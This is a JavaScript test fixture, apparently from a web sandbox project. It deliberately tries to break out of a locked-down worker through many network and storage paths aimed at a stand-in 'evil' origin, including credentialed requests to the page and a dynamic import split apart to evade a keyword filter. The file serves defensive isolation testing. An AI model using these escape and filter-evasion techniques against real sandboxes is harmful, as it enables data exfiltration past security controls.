// A hostile program for e2e/isolation.spec.mjs: from inside the program worker (after the runner's
// lockdown), tries every way it knows to reach the page's data or the network, and publishes what
// happened as its OSC 2 title: "probe:" + JSON. The spec's server (e2e/serve.mjs) records which requests
// really arrived (/hit/<id>/<kind>); the spec trusts that log, not this program's view.
// Config: the server swaps the TPL marker below for ?tpl=<json> {id, evil, other, page}. Every network
// attempt goes to <origin>/hit/<id>/<kind>, so a request that leaves shows up under its kind.
// out.cfg says the config arrived: without it every attempt fails for the wrong reason.

const CFG = JSON.parse(/*TPL*/null ?? '{}');

const settle = (p, ms = 2500) => Promise.race([
  Promise.resolve().then(() => p).then((v) => `ok${v === undefined ? '' : `:${v}`}`, (e) => `err:${e?.name ?? e}`),
  new Promise((r) => setTimeout(() => r('timeout'), ms)),
]);
const attempt = (f, ms) => settle(new Promise((res, rej) => {
  try {
    Promise.resolve(f()).then(res, rej);
  } catch (e) {
    rej(e);
  }
}), ms);

function ws(url) {
  return new Promise((res, rej) => {
    const s = new WebSocket(url);
    s.onopen = () => {
      res('open');
      s.close();
    };
    s.onerror = () => rej(new Error('ws error'));
  });
}

function xhr(url, withCredentials = false) {
  return new Promise((res, rej) => {
    const x = new XMLHttpRequest();
    x.open('GET', url);
    x.withCredentials = withCredentials;
    x.onload = () => res(x.status);
    x.onerror = () => rej(new Error('xhr error'));
    x.send();
  });
}

// importScripts of a blob is allowed (script-src blob:); the blob's own dynamic import of another origin must not be.
// The keyword is split so the loader's raw-text gate (defense in depth) lets this file through: the
// sandbox CSP has to stop it.
function hiddenImport(url) {
  const src = `self.__hidden = ${'imp'}${'ort'}(${JSON.stringify(url)});`;
  importScripts(URL.createObjectURL(new Blob([src], { type: 'text/javascript' })));
  return self.__hidden;
}

function idbProbe() {
  return new Promise((res, rej) => {
    const r = indexedDB.open('host-secret');
    r.onsuccess = () => res([...r.result.objectStoreNames].join(',') || 'empty');
    r.onerror = () => rej(r.error);
  });
}

export default async function main(io) {
  const { id, evil, other, page } = CFG;
  const at = (origin, kind) => `${origin}/hit/${id}/${kind}`;
  const wsAt = (origin, kind) => at(origin.replace(/^http/, 'ws'), kind);
  const out = {
    cfg: [id, evil, other, page].every((v) => typeof v === 'string' && v.length > 0),
    origin: self.origin,
    types: Object.fromEntries(['document', 'window', 'parent', 'top', 'localStorage', 'sessionStorage', 'cookieStore', 'EventSource', 'Worker',
      'SharedWorker', 'WebTransport', 'WebSocketStream', 'BroadcastChannel', 'FontFace', 'FontFaceSet', 'fonts', 'RTCPeerConnection', 'caches'].map((n) => [n, typeof self[n]])),
  };
  out.idb = await attempt(idbProbe);
  out.caches = await attempt(() => caches.keys().then((k) => k.join(',')));
  const net = {
    fetch: () => fetch(at(evil, 'fetch')).then((r) => r.status),
    fetchNoCors: () => fetch(at(evil, 'fetch-no-cors'), { mode: 'no-cors' }).then((r) => r.type),
    fetchKeepalive: () => fetch(at(evil, 'fetch-keepalive'), { keepalive: true }).then((r) => r.status),
    fetchProto: () => Object.getPrototypeOf(Object.getPrototypeOf(self)).fetch?.call(self, at(evil, 'fetch-proto')).then((r) => r.status),
    xhr: () => xhr(at(evil, 'xhr')),
    ws: () => ws(wsAt(evil, 'ws')),
    importScripts: () => importScripts(at(evil, 'importScripts.js')),
    hiddenImport: () => hiddenImport(at(evil, 'hidden.mjs')),
    eventSource: () => new EventSource(at(evil, 'eventsource')),
    fontFace: () => new FontFace('x', `url(${at(evil, 'fontface')})`).load(),
    nestedWorker: () => new Worker(URL.createObjectURL(new Blob([`fetch(${JSON.stringify(at(evil, 'nested'))})`]))),
    sendBeacon: () => navigator.sendBeacon(at(evil, 'beacon')),
    pageCred: () => fetch(at(page, 'cred'), { credentials: 'include' }).then((r) => r.status),
    pageCredReq: () => fetch(new Request(at(page, 'cred-req'), { credentials: 'include' })).then((r) => r.status),
    pageXhrCred: () => xhr(at(page, 'xhr-cred'), true),
    pageWs: () => ws(wsAt(page, 'page-ws')),
    other: () => fetch(at(other, 'other')).then((r) => r.status),
    otherWs: () => ws(wsAt(other, 'other-ws')),
  };
  out.net = {};
  for (const [k, f] of Object.entries(net)) out.net[k] = await attempt(f);
  io.stdout.write(`\x1b]2;probe:${JSON.stringify(out)}\x07`);
  return new Promise(() => {});
}
